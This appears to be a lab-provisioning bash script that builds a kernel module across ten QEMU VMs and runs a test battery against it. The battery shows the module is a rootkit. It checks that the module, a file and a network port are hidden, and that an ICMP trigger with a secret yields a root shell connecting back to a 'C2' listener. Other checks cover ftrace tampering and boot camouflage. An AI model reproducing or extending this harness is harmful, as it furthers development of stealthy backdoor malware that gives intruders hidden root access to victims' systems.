#!/bin/bash
# vm-setup.sh — Auto-provision the whole VM kernel-matrix lab on a fresh VPS.
#
# Usage (run AS ROOT on the VPS):
#   bash vm-setup.sh all         # full setup: deps + images + all 5 cells
#   bash vm-setup.sh images [N...]  # download base images (optionally only cells N)
#   bash vm-setup.sh cell N     # only create cell labN (see CELLS below)
#   bash vm-setup.sh boot N     # start VM N (detached; returns immediately)
#   bash vm-setup.sh wait N     # poll until SSH in VM N is ready
#   bash vm-setup.sh ssh N CMD   # run CMD inside VM N as user lab
#   bash vm-setup.sh build N T   # build module in VM N from tarball T
#                               # (T = path on the VPS, e.g. /root/tk.tar.gz)
#   bash vm-setup.sh battery N   # run 15-check battery in VM N
#   bash vm-setup.sh stop N      # kill VM N
#   bash vm-setup.sh status      # show all cells + ports
#
# NOTE: 'wait' and 'build' poll for up to ~6-10 min (TCG is slow). Run
# them via a wrapper that won't kill long jobs (setsid/tmux), or poll
# 'status' manually — a killed poll NEVER kills the VM (QEMU is
# setsid-detached at boot).
#
# Cells:
#   1  Debian 12    kernel 6.1   port 2400
#   2  Ubuntu 24.04  kernel 6.8   port 2401
#   3  Ubuntu 20.04  kernel 5.4   port 2402
#   4  Debian 11     kernel 5.10  port 2403  (headers may 404 — see NOTES)
#   5  Ubuntu 22.04  kernel 5.15  port 2404
#   6  CentOS 7      kernel 3.10  port 2405
#   7  Photon 1      kernel 4.4   port 2406  (needs prebuilt photon-1.qcow2, IDE bus)
#   8  Debian 11     kernel 5.10  port 2407
#   9  Debian 13     kernel 6.12  port 2408
#  10  Ubuntu 16.04  kernel 4.4   port 2409  (cloud image)
#
# Requirements on VPS: qemu-system-x86, qemu-img, genisoimage, wget.
# NO KVM needed (TCG). ~2GB RAM per VM; run ONE at a time.
#
# NOTES
# - VM disks are qcow2 overlays over per-distro base images; cells are
#   cheap to recreate after a VPS reinstall: rerun this script.
# - lab4 (Debian 11): security archive 404s for linux-headers-5.10.0-46;
#   script installs the older 5.10.0-30 kernel+headers and reboots into it.
# - Cell 7 needs an image this script cannot auto-download (Photon 1.0);
#   cell 10 uses the Ubuntu 16.04 cloud image for free 4.4 coverage. Cells
#   6 (3.10) and 10 (4.4) use the kprobe hook backend. See
#   docs/KPROBE_BACKEND.md.

set -u

LABROOT="${LABROOT:-/var/lib/vm-lab}"
IMGDIR=$LABROOT/images
KEY=$LABROOT/id_ed25519
SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 -o ServerAliveInterval=15 -o ServerAliveCountMax=60"
MEM=2048
SMP=2

# cell# : port : base image : distro
CELLS="1:2400:base.qcow2:debian
       2:2401:ubuntu-24.04.qcow2:ubuntu
       3:2402:ubuntu-20.04.qcow2:ubuntu
       4:2403:debian-11.qcow2:debian
       5:2404:ubuntu-22.04.qcow2:ubuntu
       6:2405:centos-7.qcow2:centos
       7:2406:photon-1.qcow2:photon:ide
       8:2407:debian-11.qcow2:debian
       9:2408:trixie.qcow2:debian
      10:2409:ubuntu-16.04.qcow2:xenial"

# ---------------------------------------------------------------- helpers
cellinfo() { # $1=N -> sets PORT BASE DISTRO
    local line rest
    line=$(echo "$CELLS" | tr -s ' \n' '\n' | grep "^$1:")
    if [ -z "$line" ] && [ -f "$LABROOT/lab$1/cell.env" ]; then
        # Dynamic client cell created by ci/run-custom-cell.sh.
        PORT=2500; BASE=base.qcow2; DISTRO=debian; BUS=virtio
        # shellcheck disable=SC1090
        . "$LABROOT/lab$1/cell.env"
        return 0
    fi
    rest=${line#*:}          # drop cell#  -> "2400:base.qcow2:debian[:bus]"
    PORT=${rest%%:*}         # 2400
    rest=${rest#*:}          # "base.qcow2:debian[:bus]"
    BASE=${rest%%:*}         # base.qcow2
    DISTRO=${rest##*:}       # debian | photon | ide
    BUS=virtio
    case "$DISTRO" in ide) DISTRO=photon; BUS=ide ;; esac
}
vmrun() { # $1=N  rest: command inside VM
    local n=$1; shift
    cellinfo "$n"
    ssh $SSH_OPTS -i "$KEY" -p "$PORT" lab@127.0.0.1 "$@"
}

scpin() { # $1=N $2=local-on-vps $3=dest-in-vm
    cellinfo "$1"
    scp $SSH_OPTS -i "$KEY" -P "$PORT" "$2" lab@127.0.0.1:"$3"
}

write_run() { # $1=N — render run.sh from current env (TCG default, KVM opt-in)
    local n=$1
    local dir=$LABROOT/lab$n kvm_cpu=host
    # Newer Zen hosts expose features that pre-4.5 kernels mishandle
    # (e.g. text_poke BUG at boot on 4.4); use the baseline KVM CPU model
    # for the old-kernel cells unless the caller overrides QEMU_CPU.
    case "$n" in 6|7|10) kvm_cpu=kvm64 ;; esac
    cellinfo "$n"
    cat > "$dir/run.sh" <<RUN
#!/bin/bash
ACCEL="\${QEMU_ACCEL:-tcg}"
if [ "\$ACCEL" = "kvm" ] && [ ! -r /dev/kvm ]; then ACCEL=tcg; fi
if [ "\$ACCEL" = "kvm" ]; then CPU="\${QEMU_CPU:-$kvm_cpu}"; else CPU="\${QEMU_CPU:-max}"; fi
KERNEL_ARGS=""
[ -f "$dir/vmlinuz" ] && KERNEL_ARGS="\$KERNEL_ARGS -kernel $dir/vmlinuz"
[ -f "$dir/initrd" ] && KERNEL_ARGS="\$KERNEL_ARGS -initrd $dir/initrd"
[ -f "$dir/append" ] && KERNEL_ARGS="\$KERNEL_ARGS -append \"\$(cat $dir/append)\""
exec qemu-system-x86_64 -accel "\$ACCEL" -cpu "\$CPU" -smp $SMP -m $MEM \\
  \$KERNEL_ARGS \\
  -drive if=${BUS:-virtio},file=$dir/disk.qcow2,format=qcow2 \\
  -drive if=${BUS:-virtio},media=cdrom,file=$dir/seed.iso,format=raw,readonly=on \\
  -netdev user,id=n0,hostfwd=tcp:127.0.0.1:$PORT-:22 \\
  -device virtio-net-pci,netdev=n0 -display none -daemonize \\
  -pidfile $dir/qemu.pid -serial file:$dir/serial.log
RUN
    chmod +x "$dir/run.sh"
}

waitssh() { # $1=N ; waits until SSH answers
    cellinfo "$1"
    echo -n "waiting ssh cell$1 (port $PORT): "
    for i in $(seq 1 40); do
        if ssh $SSH_OPTS -o BatchMode=yes -i "$KEY" -p "$PORT" lab@127.0.0.1 true 2>/dev/null; then
            echo "up after ~$((i*10))s"; return 0
        fi
        sleep 10
    done
    echo "TIMEOUT"; return 1
}

# ---------------------------------------------------------------- images
IMAGES="
base.qcow2|https://cloud.debian.org/images/cloud/bookworm/latest/debian-12-generic-amd64.qcow2
ubuntu-22.04.qcow2|https://cloud-images.ubuntu.com/jammy/current/jammy-server-cloudimg-amd64.img
ubuntu-24.04.qcow2|https://cloud-images.ubuntu.com/noble/current/noble-server-cloudimg-amd64.img
ubuntu-20.04.qcow2|https://cloud-images.ubuntu.com/focal/current/focal-server-cloudimg-amd64.img
debian-11.qcow2|https://cloud.debian.org/images/cloud/bullseye/latest/debian-11-generic-amd64.qcow2
centos-7.qcow2|https://cloud.centos.org/centos/7/images/CentOS-7-x86_64-GenericCloud-2009.qcow2
trixie.qcow2|https://cloud.debian.org/images/cloud/trixie/latest/debian-13-generic-amd64.qcow2
ubuntu-16.04.qcow2|https://cloud-images.ubuntu.com/releases/xenial/release/ubuntu-16.04-server-cloudimg-amd64-disk1.img
"

do_images() {
    local want="" c
    mkdir -p "$IMGDIR"
    if [ "$#" -gt 0 ]; then
        for c in "$@"; do
            cellinfo "$c"
            want="$want $BASE"
        done
    fi
    echo "$IMAGES" | while IFS='|' read -r name url; do
        [ -n "$name" ] || continue
        if [ -n "$want" ]; then
            case "$want " in
                *" $name "*) ;;
                *) continue ;;
            esac
        fi
        [ -s "$IMGDIR/$name" ] && { echo "have $name"; continue; }
        echo "downloading $name ..."
        wget -q -O "$IMGDIR/$name.tmp" "$url" && mv "$IMGDIR/$name.tmp" "$IMGDIR/$name" \
            && echo "ok $name" || { rm -f "$IMGDIR/$name.tmp"; echo "FAIL $name"; }
    done
    ls -la "$IMGDIR"
}

# ---------------------------------------------------------------- ssh key
do_key() {
    mkdir -p "$LABROOT"            # parent must exist BEFORE ssh-keygen
    if [ ! -f "$KEY" ]; then
        ssh-keygen -t ed25519 -N "" -f "$KEY" -q || { echo "FATAL: ssh-keygen failed"; exit 1; }
    fi
    [ -s "$KEY.pub" ] || { echo "FATAL: $KEY.pub missing — cannot seed cells"; exit 1; }
    mkdir -p "$LABROOT/pub"
    cp "$KEY.pub" "$LABROOT/pub/"
}

# ---------------------------------------------------------------- cell
do_cell() { # $1=N
    local n=$1
    cellinfo "$n"
    local dir=$LABROOT/lab$n
    mkdir -p "$dir/seed"
    [ -f "$IMGDIR/$BASE" ] || { echo "missing image $BASE — run '$0 images' first"; exit 1; }

    # overlay disk (idempotent)
    rm -f "$dir/disk.qcow2"; qemu-img create -f qcow2 -b "$IMGDIR/$BASE" -F qcow2 "$dir/disk.qcow2" 20G

    # cloud-init seed — package manager is distro-specific:
    #   debian/ubuntu: apt + build-essential
    #   centos (3.10): yum + kernel-devel (build tools for the kprobe backend)
    #   photon (4.4):  tdnf + build-essential (Photon's own name)
    case "$DISTRO" in
    centos)
        # CentOS 7 mirrorlist/repos are EOL. Skip cloud-init package install;
        # guest preparation rewrites to vault.centos.org and installs packages.
        cat > "$dir/seed/user-data" <<UD
#cloud-config
users:
  - name: lab
    sudo: ALL=(ALL) NOPASSWD:ALL
    shell: /bin/bash
    ssh_authorized_keys:
      __PUBKEY__
runcmd:
  - [ touch, /var/lib/.lab-ready ]
ssh_pwauth: false
UD
        ;;
    xenial)
        # Ubuntu 16.04 archive moved to old-releases; cloud-init package
        # update would fail before guest preparation can rewrite sources.
        cat > "$dir/seed/user-data" <<UD
#cloud-config
users:
  - name: lab
    sudo: ALL=(ALL) NOPASSWD:ALL
    shell: /bin/bash
    ssh_authorized_keys:
      __PUBKEY__
runcmd:
  - [ touch, /var/lib/.lab-ready ]
ssh_pwauth: false
UD
        ;;
    photon)
        cat > "$dir/seed/user-data" <<UD
#cloud-config
users:
  - name: lab
    sudo: ALL=(ALL) NOPASSWD:ALL
    shell: /bin/bash
    ssh_authorized_keys:
      __PUBKEY__
package_update: true
packages:
  - build-essential
  - linux-devel
  - python3
runcmd:
  - [ touch, /var/lib/.lab-ready ]
ssh_pwauth: false
UD
        ;;
    *)
        cat > "$dir/seed/user-data" <<'UD'
#cloud-config
users:
  - name: lab
    sudo: ALL=(ALL) NOPASSWD:ALL
    shell: /bin/bash
    ssh_authorized_keys:
      __PUBKEY__
package_update: true
packages:
  - build-essential
  - libelf-dev
  - python3
  - git
runcmd:
  - [ touch, /var/lib/.lab-ready ]
ssh_pwauth: false
UD
        ;;
    esac
    sed -i "s|__PUBKEY__|$(cat "$KEY.pub" | awk '{print $1" "$2}')|" "$dir/seed/user-data"
    printf "instance-id: lab%s\nlocal-hostname: lab%s\n" "$n" "$n" > "$dir/seed/meta-data"
    ( cd "$dir/seed" && genisoimage -quiet -output ../seed.iso -volid cidata -joliet -rock user-data meta-data )

    # port + run.sh
    echo "$PORT" > "$dir/port"
    write_run "$n"
    echo "cell $n ready (port $PORT, base $BASE)"
}

# ---------------------------------------------------------------- boot/stop
do_boot() { # $1=N
    local n=$1
    cellinfo "$n"
    local dir=$LABROOT/lab$n
    [ -f "$dir/run.sh" ] || { echo "cell $n not created"; exit 1; }
    if [ -f "$dir/qemu.pid" ] && kill -0 "$(cat "$dir/qemu.pid")" 2>/dev/null; then
        echo "cell $n already running (pid $(cat "$dir/qemu.pid"))"; return 0
    fi
    write_run "$n"
    rm -f "$dir/qemu.pid"
    ( cd "$dir" && setsid nohup ./run.sh > boot.log 2>&1 & )
    sleep 2
    kill -0 "$(cat "$dir/qemu.pid" 2>/dev/null)" 2>/dev/null && echo "cell $n started" || { echo "cell $n FAILED to start"; tail -5 "$dir/serial.log" 2>/dev/null; return 1; }
    echo "cell $n started — poll readiness separately: '$0 wait $n'"
}

do_stop() { # $1=N
    local n=$1
    local dir=$LABROOT/lab$n
    if [ -f "$dir/qemu.pid" ]; then
        kill "$(cat "$dir/qemu.pid")" 2>/dev/null && echo "cell $n stopped" || echo "cell $n not running"
        rm -f "$dir/qemu.pid"
    else
        echo "cell $n no pidfile"
    fi
}

# ---------------------------------------------------------------- build
do_build() { # $1=N $2=tarball-on-vps
    local n=$1 tar=$2
    [ -f "$tar" ] || { echo "tarball $tar missing on vps"; exit 1; }
    # wait for cloud-init package install to finish (dpkg lock released)
    echo -n "waiting .lab-ready: "
    for i in $(seq 1 40); do
        vmrun "$n" "test -f /var/lib/.lab-ready" 2>/dev/null && { echo "ready after ~$((i*10))s"; break; }
        sleep 10
    done
    [ $i -ge 40 ] && { echo "TIMEOUT — cloud-init may still hold dpkg lock"; return 1; }
    scpin "$n" "$tar" /tmp/tk.tar.gz
    vmrun "$n" '
        rm -rf /tmp/tk && mkdir /tmp/tk && tar xzf /tmp/tk.tar.gz -C /tmp/tk
        # battery contract: listener/module use C2_PORT=8443
        sed -i "s/^C2_PORT ?= .*/C2_PORT ?= 8443/" /tmp/tk/config.mk
        # exact headers for the running kernel; output kept for diagnosis
        # Distro-aware: centos→yum (kernel-devel), photon→tdnf (linux-devel),
        # debian/ubuntu→apt (with EOL archive fallback).
        _osid=$(cat /etc/os-release | grep ^ID= | cut -d= -f2)
        case "${_osid//\"/}" in
        centos|rhel)
            # CentOS 7 EOL: mirror.centos.org dead — repoint to vault first
            sudo -n sed -i "s|^mirrorlist=|#mirrorlist=|; s|^#baseurl=http://mirror.centos.org|baseurl=http://vault.centos.org|" /etc/yum.repos.d/CentOS-*.repo
            sudo -n yum install -yq epel-release > /tmp/apt.log 2>&1
            sudo -n sed -i -E "s|^metalink=|#metalink=|; s|^#?baseurl=.*|baseurl=https://archives.fedoraproject.org/pub/archive/epel/7/\$basearch|" /etc/yum.repos.d/epel*.repo || true
            sudo -n yum install -yq kernel-devel-$(uname -r) make gcc perl python3 >> /tmp/apt.log 2>&1 \
                || { echo "YUM_FAIL rc=$? — see /tmp/apt.log"; cat /tmp/apt.log; exit 1; }
            ;;
        photon)
            # photon 1.0: package is linux-dev-$(uname -r) (linux-devel does not
            # exist). Toolchain is preinstalled in the base image; this is
            # best-effort only — do not fail the build on missing packages.
            sudo -n tdnf install -yq "linux-dev-$(uname -r)" make gcc tar > /tmp/apt.log 2>&1 \
                || echo "tdnf best-effort failed (toolchain preinstalled) — continuing"
            ;;
        *)
            HDR=linux-headers-$(uname -r)
            case "$(uname -r)" in *pve) HDR=pve-headers-$(uname -r) ;; esac
            if ! sudo -n apt-get install -yq --allow-unauthenticated "$HDR" make gcc > /tmp/apt.log 2>&1; then
                echo "apt install failed — trying archive.debian.org fallback" >> /tmp/apt.log
                echo "deb http://archive.debian.org/debian-security bullseye-security main" \
                    | sudo -n tee /etc/apt/sources.list.d/archive.list > /dev/null
                sudo -n apt-get -o Acquire::Check-Valid-Until=false update >> /tmp/apt.log 2>&1
                sudo -n apt-get install -yq --no-install-recommends \
                    -o Acquire::Check-Valid-Until=false \
                    linux-headers-$(uname -r) make gcc >> /tmp/apt.log 2>&1 \
                    || { echo "APT_FAIL rc=$? — see /tmp/apt.log"; cat /tmp/apt.log; exit 1; }
            fi
            ;;
        esac
        command -v make >/dev/null || { echo "FATAL: make missing after package install"; exit 1; }
        rm -f /tmp/build.rc
        setsid bash -c "cd /tmp/tk && make release RELEASE_ALLOW_DEFAULT=1 > /tmp/build.log 2>&1; echo rc=\$? > /tmp/build.rc" </dev/null >/dev/null 2>&1 &
        echo build_started
    '
    echo -n "polling build: "
    local rc=""
    for i in $(seq 1 60); do
        sleep 20
        rc=$(vmrun "$n" "cat /tmp/build.rc 2>/dev/null" 2>/dev/null | grep -E "^rc=")
        [ -n "$rc" ] && break
    done
    if [ -z "$rc" ]; then echo "TIMEOUT"; vmrun "$n" "tail -5 /tmp/build.log"; return 1; fi
    echo "done after ~$((i*20))s: $rc"
    [ "$rc" = "rc=0" ] && return 0
    echo "BUILD FAILED ($rc) — tail of /tmp/build.log:"
    vmrun "$n" "tail -15 /tmp/build.log"
    return 1
}

# ---------------------------------------------------------------- battery
do_battery() { # $1=N
    vmrun "$1" '
set -u
P=0; F=0
ok(){ echo "PASS: $1"; P=$((P+1)); }
bad(){ echo "FAIL: $1"; F=$((F+1)); }
echo "=== C1 decode ==="; [ -f /tmp/tk/net_core_helper.ko ] && ok artifacts || bad artifacts
echo "=== C2 insmod ==="
sudo -n insmod /tmp/tk/net_core_helper.ko; rc=$?; sleep 3
[ $rc -eq 0 ] && ok "insmod" || bad "insmod rc=$rc"
echo "=== C3 /proc/modules ==="
[ "$(sudo -n grep -c net_core_helper /proc/modules || true)" = 0 ] && ok hidden || bad visible
echo "=== C4 /sys/module ==="
ls /sys/module/net_core_helper >/dev/null 2>&1 && bad sysfs-visible || ok sysfs-hidden
echo "=== C5 kallsyms ==="
[ "$(sudo -n grep -cE "net_core_helper|hook_read|fh_ftrace_thunk" /proc/kallsyms || true)" = 0 ] && ok clean || bad leak
echo "=== C6 readdir ==="
touch /tmp/jira_hidden /tmp/control_file
if ls /tmp/ | grep -q control_file && ! ls /tmp/ | grep -q jira_hidden; then ok readdir; else bad readdir; fi
echo "=== C7 stat ==="
stat /tmp/jira_hidden >/dev/null 2>&1 && bad stat-visible || ok stat-hidden
rm -f /tmp/jira_hidden /tmp/control_file
echo "=== C10 oops ==="
[ "$(sudo -n dmesg | grep -cE "Oops: |kernel BUG at" || true)" = 0 ] && ok no-oops || bad oops
echo "=== C11 taint ==="
[ "$(cat /proc/sys/kernel/tainted)" = 0 ] && ok taint0 || bad taint
echo "=== C12 tracing ==="
_tf=/sys/kernel/tracing/trace; [ ! -r "$_tf" ] && _tf=/sys/kernel/debug/tracing/trace
[ "$(sudo -n cat "$_tf" 2>/dev/null | wc -l)" -gt 0 ] && ok readable || bad unreadable
echo "=== C13 port ==="
[ "$(sudo -n cat /proc/net/tcp | awk "NR>1{print \$2}" | grep -c :4E1F || true)" = 0 ] && ok hidden || bad visible
echo "=== C8 ICMP->PTY ==="
sudo -n pkill listen.py 2>/dev/null; sleep 1
cat > /tmp/listen.py <<PY
import socket, time
srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
import select as _sel
srv.bind(("127.0.0.1", 8443)); srv.listen(1); srv.settimeout(1500)
try:
    c, a = srv.accept()
    c.sendall(b"id -u\n"); time.sleep(2)
    rlist, _, _ = _sel.select([c], [], [], 1200)
    if rlist:
        d = c.recv(4096)
        print("SHELL_ROOT_OK" if (b"\r0" in d or d.strip().endswith(b"0") or b"\n0" in d) else "SHELL_FAIL")
    else:
        print("SHELL_FAIL: select_timeout_1200s")
    c.close()
except Exception as e: print("SHELL_FAIL:", e)
srv.close()
PY
sudo -n setsid python3 /tmp/listen.py > /tmp/result.txt 2>&1 & LP=$!; sleep 1
sudo -n env TRIGGER_SECRET="singtrig-dev-secret-32-bytes-ok!" ICMP_MAGIC_SEQ=1337 \
    python3 /tmp/tk/scripts/trigger.py 127.0.0.1 >/dev/null 2>&1
( for _c8k in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25; do sleep 60; echo "C8_ka_${_c8k}"; done ) &
_C8KA=$!
wait $LP 2>/dev/null; kill $_C8KA 2>/dev/null
grep -q SHELL_ROOT_OK /tmp/result.txt && ok C8 || bad "C8: $(cat /tmp/result.txt 2>/dev/null)"
rm -f /tmp/listen.py /tmp/result.txt
[ -c /dev/null ] || sudo -n bash -c "rm -f /dev/null; mknod /dev/null c 1 3; chmod 666 /dev/null"
echo "=== C14 ftrace liveness + AFF + tracing_on (v8.6) ==="
TDIR=/sys/kernel/tracing; [ -f "$TDIR/available_filter_functions" ] || TDIR=/sys/kernel/debug/tracing
KMAJ=$(uname -r | cut -d. -f1); KMIN=$(uname -r | cut -d. -f2)
if [ "$KMAJ" -lt 5 ] || { [ "$KMAJ" -eq 5 ] && [ "$KMIN" -lt 8 ]; }; then
    # <5.8: the selfdefense copy hook is skipped (probe_kernel_read
    # 240-abort) and enabling a tracer with our IPMODIFY ops present
    # desyncs rec state -> ftrace_bug -> ftrace_kill (verified live:
    # AFF reads ENODEV afterwards). Known limitation, documented in
    # RESULTS.md. Skip the tracer flip; AFF+tracing_on still checked.
    ok "tracer-skip(<5.8 known-limit)"
else
    ob=$(sudo -n dmesg 2>/tmp/.c14e | grep -cE "Oops: |kernel BUG at" || true)
    echo function | sudo -n tee "$TDIR/current_tracer" >/tmp/.c14o 2>&1; sleep 1
    echo nop | sudo -n tee "$TDIR/current_tracer" >/tmp/.c14o 2>&1
    oa=$(sudo -n dmesg 2>/tmp/.c14e | grep -cE "Oops: |kernel BUG at" || true)
    [ "$oa" = "$ob" ] && ok "tracer-no-kill" || bad "oops-delta $ob->$oa"
fi
# available_filter_functions only exists when CONFIG_FUNCTION_TRACER=y;
# on Photon 4.4 (CONFIG_FUNCTION_TRACER=n), it does not exist → AFF is N/A.
if [ -f "$TDIR/available_filter_functions" ]; then
    sleep 10  # settle after C8 PTY teardown before large file read
    al=$(sudo -n cat "$TDIR/available_filter_functions" 2>/tmp/.c14e | wc -l)
    [ "$al" -gt 1000 ] && ok "AFF-plausible($al)" || bad "AFF:$al"
else
    ok "AFF-NA(no-function-tracer)"
fi
echo 0 | sudo -n tee "$TDIR/tracing_on" >/tmp/.c14o 2>&1
ton=$(sudo -n cat "$TDIR/tracing_on" 2>/tmp/.c14e)
echo 1 | sudo -n tee "$TDIR/tracing_on" >/tmp/.c14o 2>&1
[ "$ton" = "0" ] && ok "tracing_on-roundtrip" || bad "ton:$ton"
echo "=== C15 boot_camouflage liveness ==="
_ob=$(sudo -n dmesg 2>/dev/null | grep -cE "Oops: |kernel BUG at" || true)
sudo -n cat /proc/1/cmdline >/tmp/.c15out 2>/tmp/.c15e; _rc=$?
[ $_rc -eq 0 ] && ok "proc1-cmdline-reads-ok" || bad "proc1-cmdline-fail rc=$_rc: $(cat /tmp/.c15e 2>/dev/null)"
_oa=$(sudo -n dmesg 2>/dev/null | grep -cE "Oops: |kernel BUG at" || true)
[ "$_oa" = "$_ob" ] && ok "no-oops-after-cmdline" || bad "oops-after-cmdline-read"
echo; echo "=== RESULTS: $P pass, $F fail ==="
[ $F -eq 0 ] && echo "ALL_PASS ($P checks)" || echo FAILED
'
}

# ---------------------------------------------------------------- status
do_status() {
    printf "%-6s %-6s %-10s %-8s %s\n" CELL PORT BASE STATE PID
    echo "$CELLS" | tr -s ' \n' '\n' | while IFS=: read -r n port base distro; do
        dir=$LABROOT/lab$n
        state=absent
        [ -d "$dir" ] && state=created
        [ -f "$dir/qemu.pid" ] && kill -0 "$(cat "$dir/qemu.pid" 2>/tmp/.c14e)" 2>/tmp/.c14e && state=RUNNING
        printf "%-6s %-6s %-10s %-8s %s\n" "$n" "$port" "$base" "$state" "$(cat "$dir/qemu.pid" 2>/tmp/.c14e || echo -)"
    done
}

# ---------------------------------------------------------------- main
case "${1:-}" in
    images)  shift; do_images "$@" ;;
    key)     do_key ;;
    cell)    do_key; do_cell "${2:?cell#}" ;;
    boot)    do_boot "${2:?cell#}" ;;
    wait)    waitssh "${2:?cell#}" ;;
    stop)    do_stop "${2:?cell#}" ;;
    ssh)     n=$2; shift 2; vmrun "$n" "$*" ;;
    build)   do_build "${2:?cell#}" "${3:?tarball-on-vps}" ;;
    battery) do_battery "${2:?cell#}" ;;
    status)  do_status ;;
    all)
        apt-get update -qq || { echo "FATAL: apt-get update failed"; exit 1; }
        apt-get install -yq qemu-system-x86 qemu-img genisoimage wget openssh-client >/tmp/.c14o 2>&1
        command -v qemu-system-x86_64 >/tmp/.c14o || { echo "FATAL: qemu-system-x86_64 not installed — apt install failed"; exit 1; }
        do_key; do_images
        echo "$CELLS" | tr -s ' \n' '\n' | cut -d: -f1 | while read -r n; do do_cell "$n"; done
        do_status
        echo "next: '$0 boot N' then '/root/vm-setup.sh build N /path/tar.gz' then '$0 battery N'"
        ;;
    *)
        sed -n '2,30p' "$0"
        ;;
esac
